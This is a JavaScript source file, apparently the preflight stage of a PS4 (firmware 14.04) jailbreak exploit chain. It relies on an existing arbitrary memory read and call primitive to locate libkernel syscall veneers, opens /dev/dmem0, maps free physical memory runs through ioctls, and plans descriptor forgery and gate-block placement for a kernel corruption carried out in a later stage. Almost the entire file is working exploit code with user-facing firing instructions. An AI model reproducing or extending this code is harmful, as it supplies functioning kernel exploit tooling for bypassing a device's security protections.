/* stages/00_preflight.js - PREFLIGHT-1404: the read-only half of step 1.
 *
 * Why this exists
 * ---------------
 * Step 1 (stages/01_fire_bh.js) halts with
 *     "assertion failed -- NOTHING fired, no pool opened"
 * when the DMEM free map of THIS boot cannot host its plan. Nothing is
 * written on that path (it only queried the free map and closed /dev/dmem0),
 * but on a TV the message is cryptic, and one usual cause is that the console
 * was already used / jailbroken in the same boot (one fire per boot: the
 * previous fire's pools are kept open and the map is fragmented). The only
 * cure is a full power-off (cold boot).
 *
 * So this stage runs the SAME planning search as step 1 BEFORE any pool is
 * opened, any bit is written or any mmap is issued:
 *
 *   - scans the libkernel veneers for open(5) / close(6) / ioctl(54)
 *   - opens /dev/dmem0 and enumerates the free runs by bisection
 *     (ioctl 0xC0208016 returns the LARGEST free run in a range)
 *   - bisects the gate region (pa hi 0x26..0x50) the same way and keeps
 *     EVERY free run, not just the largest (a PS4 Pro CUH-7200 / 14.04 boot
 *     showed low runs "0x43+29","0x1ae0+2656" with the gate region's largest
 *     run at 0x60000+704, so the single-run window stopped at q=0x4B while
 *     the only usable Z qword was 0x1AE0 -> q=0x6B -> Jgate 0x60A81..0x60AB5)
 *   - derives Q_LO..Q_HI over the full structural range 0x41..0x7F: a q is
 *     feasible when its Jgate window [idxA*64+1, idxA*64+53] touches ANY
 *     gate run
 *   - walks the four sweep plans and the (q, bit-offset, ORD0) + gate-block
 *     search exactly as stage 01 does, including its live jFree() checks
 *   - closes /dev/dmem0 and returns
 *       { verdict: "PLAN-OK" }                       -> press may fire
 *       { verdict: "NO-PLAN", failed: [...], ... }   -> cold boot needed
 *       { verdict: "PREFLIGHT-FAIL", why: ... }      -> primitive/veneer issue
 *
 * Only the free-run query ioctl is ever issued: no import, no release, no
 * mmap, no write. Safe to run on any boot and repeatable.
 */
(function () {
  var r = { preflight: "PREFLIGHT-1404", read_only: true };
  function h32(v) { return "0x" + (v >>> 0).toString(16); }
  function hx(hi, lo) {
    return "0x" + (hi >>> 0).toString(16) + ("00000000" + (lo >>> 0).toString(16)).slice(-8);
  }
  function ncnt(o) { var n = 0; for (var zz in o) if (o.hasOwnProperty(zz)) n++; return n; }

  var e = libkernelBase.add32(off.k__error);
  function E() { var qq = callAddr(e); return p.read4(new int64(qq.lo, qq.hi)) | 0; }
  function veneerAt(rva) {
    var a = libkernelBase.add32(rva >>> 0), v = p.read8(a);
    if ((v.low & 0x00ffffff) !== 0xc0c748 || (v.hi >>> 24) !== 0x49) return null;
    var num = ((v.low >>> 24) | ((v.hi & 0x00ffffff) << 8)) >>> 0;
    var plain = p.read1(a.add32(12)) === 0x72 && p.read1(a.add32(13)) === 0x01
             && p.read1(a.add32(14)) === 0xc3;
    return { num: num, plain: plain, addr: a };
  }

  /* ---- 1. veneers: only the three this stage calls ------------------ */
  var WANT = { 5: null, 6: null, 54: null };
  for (var rva = 0x10000; rva < 0x80000; rva += 8) {
    var vv = veneerAt(rva);
    if (vv && vv.plain && WANT.hasOwnProperty(vv.num) && WANT[vv.num] === null) WANT[vv.num] = vv;
  }
  var miss = [];
  if (!WANT[5]) miss.push(5);
  if (!WANT[6]) miss.push(6);
  if (!WANT[54]) miss.push(54);
  if (miss.length) {
    return { preflight: "PREFLIGHT-1404", read_only: true, verdict: "PREFLIGHT-FAIL",
      ok: false, why: "missing veneers " + miss.join(",") + " -- the primitive is not what 14.04 expects" };
  }

  /* ---- 2. open /dev/dmem0 ------------------------------------------- */
  var PATH = alloc(0x20); PATH.u8.fill(0);
  var ps = "/dev/dmem0";
  for (var k = 0; k < ps.length; k++) PATH.u8[k] = ps.charCodeAt(k);
  var dfd = callAddr(WANT[5].addr, PATH.addr, 0, 0).i32 | 0;
  if (dfd < 0) {
    return { preflight: "PREFLIGHT-1404", read_only: true, verdict: "PREFLIGHT-FAIL",
      ok: false, why: "open /dev/dmem0 errno " + E() };
  }
  function closeDfd() { try { callAddr(WANT[6].addr, dfd); } catch (ignored) { } }

  var Q = alloc(0x40);
  function dq(sLo, sHi, eLo, eHi, al) {
    Q.u8.fill(0);
    Q.dv.setUint32(0x00, sLo >>> 0, true); Q.dv.setUint32(0x04, sHi >>> 0, true);
    Q.dv.setUint32(0x08, eLo >>> 0, true); Q.dv.setUint32(0x0c, eHi >>> 0, true);
    Q.dv.setUint32(0x10, al >>> 0, true);  Q.dv.setUint32(0x14, 0, true);
    var rc = callAddr(WANT[54].addr, dfd, 0xC0208016, Q.addr).i32 | 0;
    if (rc !== 0) return { rc: rc, errno: E() };
    var aLo = Q.dv.getUint32(0x00, true) >>> 0, aHi = Q.dv.getUint32(0x04, true) >>> 0;
    var zLo = Q.dv.getUint32(0x18, true) >>> 0, zHi = Q.dv.getUint32(0x1c, true) >>> 0;
    return {
      rc: 0, paLo: aLo, paHi: aHi, pa: hx(aHi, aLo), sizeLo: zLo, sizeHi: zHi,
      blk: (((aHi - 0x20) >>> 0) * 65536) + ((aLo >>> 16) >>> 0),
      nblk: (((zHi >>> 0) * 65536) + ((zLo >>> 0) >>> 16)) >>> 0
    };
  }
  function paOf(b) { return { lo: ((b & 0xFFFF) << 16) >>> 0, hi: (0x20 + (b >>> 16)) >>> 0 }; }
  function jFree(J) {
    var a = paOf(J);
    var z = dq(a.lo, a.hi, (a.lo + 0x10000) >>> 0, a.hi, 0x10000);
    return (z.rc === 0) && (z.blk === J);
  }
  /* bisect [loBlk, hiBlk) into every free run the ioctl can see */
  function bisectRuns(loBlk, hiBlk, maxIo, maxRuns) {
    var out = [], WL = [[loBlk, hiBlk]], nIo = 0;
    while (WL.length > 0 && nIo < maxIo && out.length < maxRuns) {
      nIo++;
      var seg = WL.pop();
      if (seg[1] - seg[0] < 1) continue;
      var sA = paOf(seg[0]), eA = paOf(seg[1]);
      var q0 = dq(sA.lo, sA.hi, eA.lo, eA.hi, 0x10000);
      if (q0.rc !== 0 || q0.nblk === 0) continue;
      if (q0.blk < seg[0] || (q0.blk + q0.nblk) > seg[1]) continue;
      out.push({ lo: q0.blk, n: q0.nblk, hi: q0.blk + q0.nblk - 1 });
      WL.push([seg[0], q0.blk]);
      WL.push([q0.blk + q0.nblk, seg[1]]);
    }
    out.sort(function (a, b) { return a.lo - b.lo; });
    return { runs: out, ioctls: nIo };
  }

  /* ---- 3. low free runs (same walk as stage 01) --------------------- */
  var low = bisectRuns(0x000000, 0x040000, 300, 64);
  var runs = low.runs, guard = low.ioctls;
  var runTxt = [];
  for (var ri = 0; ri < runs.length; ri++) runTxt.push(h32(runs[ri].lo) + "+" + runs[ri].n);
  if (!runs.length) {
    closeDfd();
    return { preflight: "PREFLIGHT-1404", read_only: true, verdict: "NO-PLAN", ok: false,
      free_runs: [], failed: ["no_free_dmem_run"], why: "no free dmem run -- cold boot the PS4" };
  }
  var R0 = runs[0].lo, RN = runs[0].n;
  var RUNS = [];
  for (var rr = 0; rr < runs.length; rr++) RUNS.push({ lo: runs[rr].lo, n: runs[rr].n });
  function rFree(b, n) {
    for (var rj = 0; rj < RUNS.length; rj++)
      if (b >= RUNS[rj].lo && (b + n) <= (RUNS[rj].lo + RUNS[rj].n)) return true;
    return false;
  }

  /* ---- 4. EVERY gate-region free run (pa hi 0x26..0x50 = 0x60000..0x300000) */
  var gate = bisectRuns(0x60000, 0x300000, 300, 64);
  var GRUNS = gate.runs, gguard = gate.ioctls;
  var gateTxt = [];
  for (var gi0 = 0; gi0 < GRUNS.length; gi0++) gateTxt.push(h32(GRUNS[gi0].lo) + "+" + GRUNS[gi0].n);
  function inGate(J) {
    for (var gi = 0; gi < GRUNS.length; gi++)
      if (J >= GRUNS[gi].lo && J <= GRUNS[gi].hi) return true;
    return false;
  }
  var NP = 1, IDX_W = 0x17BB, BIT_W = 0x3F, IDX_FB = 0x17BA, BIGVA = 0x8000000;
  var Q_LO = 0x41, Q_HI = 0x4B;
  if (GRUNS.length) {
    var qMin = -1, qMax = -1;
    for (var qq = 0x41; qq <= 0x7F; qq++) {        // 0x7F: q>>6 must stay 1
      var wLo = ((0x17BF + qq) * 64 + 1) >>> 0, wHi = ((0x17BF + qq) * 64 + 53) >>> 0;
      for (var gi2 = 0; gi2 < GRUNS.length; gi2++) {
        if (GRUNS[gi2].hi >= wLo && GRUNS[gi2].lo <= wHi) {
          if (qMin < 0) qMin = qq;
          qMax = qq; break;
        }
      }
    }
    if (qMin < 0) { Q_LO = 0x41; Q_HI = 0x40; }    // empty window
    else { Q_LO = qMin; Q_HI = qMax; }
  }
  var qWinTxt = h32(Q_LO) + ".." + h32(Q_HI);
  var gateRegion = GRUNS.length
    ? { measured: true, n_runs: GRUNS.length, runs: gateTxt, ioctls: gguard,
        Q_LO: h32(Q_LO), Q_HI: h32(Q_HI) }
    : { measured: false, why: "no free run at pa hi 0x26..0x50, historical 0x41..0x4B", ioctls: gguard };
  if (Q_HI < Q_LO) {
    closeDfd();
    return { preflight: "PREFLIGHT-1404", read_only: true, verdict: "NO-PLAN", ok: false,
      free_runs: runTxt, gate_runs: gateTxt, q_window: qWinTxt, failed: ["gate_region_empty"],
      gate_region: gateRegion,
      why: "no gate-region free block matches any Jgate window for q 0x41..0x7F ("
        + (gateTxt.length ? gateTxt.join(" ") : "no gate run") + ") -- cold boot the PS4; "
        + "if this repeats on a cold boot, send this answer" };
  }
  var IDX_CEIL = 0x17BF + Q_HI, IDX_FLOOR = 0x17BF + Q_LO;

  /* ---- 5. the four sweep plans, same descriptor math as stage 01 ---- */
  var SWEEP_PLANS = [[256, 0x10000, 0x5200000],
                     [128, 0x10000, 0x5200000],
                     [ 64, 0x10000, 0x5200000],
                     [ 32, 0x10000, 0x5200000]];
  var q = -1, Z = -1, ORD0 = -1, NEED = -1, NORD = -1, NDESC_PLAN = -1, NFORGE_PLAN = -1;
  var KMAX_FORGE = -1, FB_LOG2 = -1, DESC_FB = 0, NSWEEP = 0, SPACING = 0, PHYS0 = 0;
  var DESC0 = 0, DESCSTEP = 0, PLANTRY = [];
  for (var cI = 0; cI < SWEEP_PLANS.length && Z < 0; cI++) {
    NSWEEP = SWEEP_PLANS[cI][0];
    SPACING = SWEEP_PLANS[cI][1];
    PHYS0 = SWEEP_PLANS[cI][2];
    DESCSTEP = (SPACING / 0x10000) >>> 0;
    DESC0 = ((PHYS0 + 0x10000) >>> 16) >>> 0;
    var leaf0 = {}, lv10 = {}, lv20 = {};
    for (var _ai = 0; _ai < NSWEEP; _ai++) {
      var _ad = (DESC0 + _ai * DESCSTEP) >>> 0, _ak = _ad >>> 6;
      leaf0[_ak + ":" + (_ad & 63)] = 1;
      lv10[(0x1000 + (_ak >>> 6)) + ":" + (_ak & 63)] = 1;
      lv20[(_ak >>> 6)] = 1;
    }
    KMAX_FORGE = ((DESC0 + (NSWEEP - 1) * DESCSTEP) >>> 0) >>> 6;
    FB_LOG2 = -1;
    for (var _fb = 0; _fb < 31; _fb++) if ((1 << _fb) === NSWEEP) FB_LOG2 = _fb;
    DESC_FB = FB_LOG2 < 0 ? 0
              : ((0x10000000 | (IDX_FB << 6) | (32 + FB_LOG2)) >>> 0);
    NFORGE_PLAN = ncnt(leaf0) + ncnt(lv10) + ncnt(lv20);
    NDESC_PLAN = 48 + NFORGE_PLAN + 1;
    NORD = NDESC_PLAN + 8;
    NEED = NP * NORD + 1 + 25;

    for (var qc = Q_LO; qc <= Q_HI && Z < 0; qc++) {
      if ((0x17BF + qc) > IDX_CEIL) break;
      if ((0x17BF + qc) < IDX_FLOOR) continue;
      for (var bo = 0; bo <= 52 && Z < 0; bo++) {
        var zc = qc * 64 + bo;
        if ((zc + 11) > (qc * 64 + 63)) break;
        if (zc < R0) continue;
        if (!rFree(zc, 12)) continue;
        if (GRUNS.length) {
          var _jgc = (((0x17BF + qc) * 64) + ((zc + 1) & 63)) >>> 0;
          if (!inGate(_jgc)) continue;
        }
        var PW_LO = Q_LO * 64, PW_HI = Q_HI * 64 + 63;
        var candRaw = [];
        for (var cr0 = 0; cr0 < RUNS.length; cr0++) {
          candRaw.push(RUNS[cr0].lo);
          if (RUNS[cr0].n > NEED) candRaw.push(RUNS[cr0].lo + RUNS[cr0].n - NEED);
        }
        candRaw.push(qc * 64 + 64);
        var cand = [], candLate = [];
        for (var cr1 = 0; cr1 < candRaw.length; cr1++) {
          var cv = candRaw[cr1];
          if (cv < 0) continue;
          var cvs = (cv < R0) ? R0 : cv;
          if ((cvs + NEED) <= PW_LO || cvs > PW_HI) cand.push(cv);
          else candLate.push(cv);
        }
        for (var cr2 = 0; cr2 < candLate.length; cr2++) cand.push(candLate[cr2]);
        for (var ci = 0; ci < cand.length && Z < 0; ci++) {
          var o0c = cand[ci];
          if (o0c < 0) continue;
          if (o0c < R0) o0c = R0;
          if (!((o0c + NEED) <= zc || o0c > (zc + 11))) continue;
          if (!rFree(o0c, NEED)) continue;
          q = qc; Z = zc; ORD0 = o0c;
        }
      }
    }
    PLANTRY.push({ nsweep: NSWEEP, need: NEED, nord: NORD, fits: Z >= 0 });
  }

  /* ---- 6. live confirmations (same ioctl count as stage 01) --------- */
  var liveOK = Z >= 0;
  if (liveOK) for (var fz = 0; fz < 12 && liveOK; fz++) if (!jFree(Z + fz)) liveOK = false;
  if (liveOK) for (var fo = 0; fo < NEED && liveOK; fo++) if (!jFree(ORD0 + fo)) liveOK = false;
  if (!liveOK) { q = -1; Z = -1; ORD0 = -1; }
  var idxA = Z < 0 ? -1 : (0x17BF + q) >>> 0;

  /* ---- 7. gate-block search (same as stage 01) ---------------------- */
  var gateSearch = { n_tried: 0, chosen: null, verdict: null };
  if (Z >= 0) {
    var Zbase = q * 64, boNow = Z - Zbase, okGate = false;
    for (var gb = boNow; gb <= 52 && !okGate; gb++) {
      var zc2 = Zbase + gb;
      if ((zc2 + 11) > (Zbase + 63)) break;
      if (zc2 < R0) continue;
      if (((zc2 + 9) & 63) <= ((zc2 + 7) & 63)) continue;
      if (!((ORD0 + NEED) <= zc2 || ORD0 > (zc2 + 11))) continue;
      if (!rFree(zc2, 12)) continue;
      var jg2 = (idxA * 64 + ((zc2 + 1) & 63)) >>> 0;
      if (GRUNS.length && !inGate(jg2)) continue;
      var gf2 = jFree(jg2);
      gateSearch.n_tried++;
      if (!gf2) continue;
      var pf2 = true;
      for (var fz2 = 0; fz2 < 12 && pf2; fz2++) if (!jFree(zc2 + fz2)) pf2 = false;
      if (!pf2) continue;
      Z = zc2; okGate = true;
      gateSearch.chosen = { bo: gb, Z: h32(zc2), Jgate: h32(jg2), moved_by: gb - boNow };
    }
    if (!okGate) {
      gateSearch.verdict = "no bit offset in leaf qword " + h32(q)
        + " has BOTH 12 free prime blocks and a free gate block";
      q = -1; Z = -1; ORD0 = -1; idxA = -1;
    }
  }

  /* ---- 8. the gate-block live check + the same assertion set ------- */
  var DESC_W = (0x10000000 | (IDX_W << 6) | BIT_W) >>> 0;
  var gFree = 0;
  if (Z >= 0) for (var pi0 = 0; pi0 < NP; pi0++) {
    var kb = Z + pi0 * 3, m1 = kb + 1;
    var Jg = (idxA * 64 + (m1 & 63)) >>> 0;
    if (jFree(Jg)) gFree++;
  }
  var A = {
    f1_window: Z >= 0,
    f2_island: Z >= 0 && idxA <= IDX_CEIL && idxA >= IDX_FLOOR,
    f2_gate_lvl1_path: Z >= 0 && (idxA >>> 6) === 0x60,
    f2_vtree_path: Z >= 0 && (q >>> 6) === 1,
    f3_qword: Z >= 0 && ((Z + 11) >>> 6) === q,
    f4_above_run: Z >= 0 && Z >= R0,
    f5_prime_hi: Z >= 0 && ((Z + 9) & 63) > ((Z + 7) & 63),
    f6_gate_lands: Z >= 0 && (0x8278 + idxA * 8 - 0x14000) === (0x70 + q * 8),
    f7_any_gate: gFree > 0,
    f8_triple_math: (0x8278 + IDX_W * 8 - 0x14000) === 0x50,
    f9_triple_desc: ((DESC_W >>> 6) & 0xFFFF) === IDX_W && (DESC_W & 63) === BIT_W
                    && (DESC_W & 0x800000) === 0,
    f10_prop_safe: (0x8278 + 0x1040 * 8) < 0x10480,
    f11_state_live: (DESC_W & 0x30000000) === 0x10000000,
    f12_state_not_panic: (DESC_W & 0x30000000) !== 0x20000000
                         && (DESC_W & 0x30000000) !== 0x30000000,
    f13_leaf_in_obj: (0x8278 + KMAX_FORGE * 8) < 0x10480,
    f13_lvl1_in_obj: (0x10278 + (KMAX_FORGE >>> 6) * 8) < 0x10480,
    f13_lvl2_bit_ok: (KMAX_FORGE >>> 6) <= 63,
    f14_desc_fits: NORD >= NDESC_PLAN,
    f15_sweep_fits: ((NSWEEP + 1216) * 0x10000) >= NSWEEP * 0x10000,
    f15_vmap_fits: (NORD * 0x10000) <= BIGVA,
    f16_freeB_pow2: FB_LOG2 >= 0,
    f16_freeB_desc: DESC_FB !== 0 && (DESC_FB & 0x800000) === 0
                    && ((DESC_FB >>> 6) & 0xFFFF) === IDX_FB
                    && (DESC_FB & 0x30000000) === 0x10000000,
    f16_freeB_lands: (0x8278 + IDX_FB * 8 - 0x14000) === 0x48
  };
  var ORDER = ["f1_window", "f2_island", "f2_gate_lvl1_path", "f2_vtree_path",
    "f3_qword", "f4_above_run", "f5_prime_hi", "f6_gate_lands", "f7_any_gate",
    "f8_triple_math", "f9_triple_desc", "f13_leaf_in_obj", "f13_lvl1_in_obj",
    "f13_lvl2_bit_ok", "f14_desc_fits", "f15_sweep_fits", "f15_vmap_fits",
    "f16_freeB_pow2", "f16_freeB_desc", "f16_freeB_lands", "f11_state_live",
    "f12_state_not_panic", "f10_prop_safe"];
  var failed = [];
  for (var ai = 0; ai < ORDER.length; ai++) if (!A[ORDER[ai]]) failed.push(ORDER[ai]);
  closeDfd();

  var ok = failed.length === 0;
  var plan = ok ? {
    q: h32(q), Z: h32(Z), idxA: h32(idxA), ORD0: h32(ORD0), NSWEEP: NSWEEP,
    NEED: NEED, NORD: NORD, KMAX: h32(KMAX_FORGE),
    gate_block: h32((idxA * 64 + ((Z + 1) & 63)) >>> 0)
  } : null;
  var why = ok
    ? "this boot's DMEM map can host the step-1 plan; safe to fire"
    : (Z < 0 && gateSearch.verdict
        ? gateSearch.verdict + " -- cold boot the PS4 and press JB once"
        : "no free window fits this boot's DMEM map -- the console was most likely "
          + "already used or jailbroken in this boot (one fire per boot). Fully power "
          + "off the PS4 (cold boot), wait 10 s, boot it, open this page and press JB once.");

  /* Important keys FIRST: the page shows only the first ~1.4 KB of the answer. */
  return {
    preflight: "PREFLIGHT-1404",
    read_only: true,
    verdict: ok ? "PLAN-OK" : "NO-PLAN",
    ok: ok,
    free_runs: runTxt,
    gate_runs: gateTxt,
    q_window: qWinTxt,
    failed: failed,
    plan: plan,
    why: why,
    gate_search: gateSearch,
    gate_region: gateRegion,
    plan_tries: PLANTRY,
    assertions: A,
    map_ioctls: guard,
    gate_ioctls: gguard
  };
})()
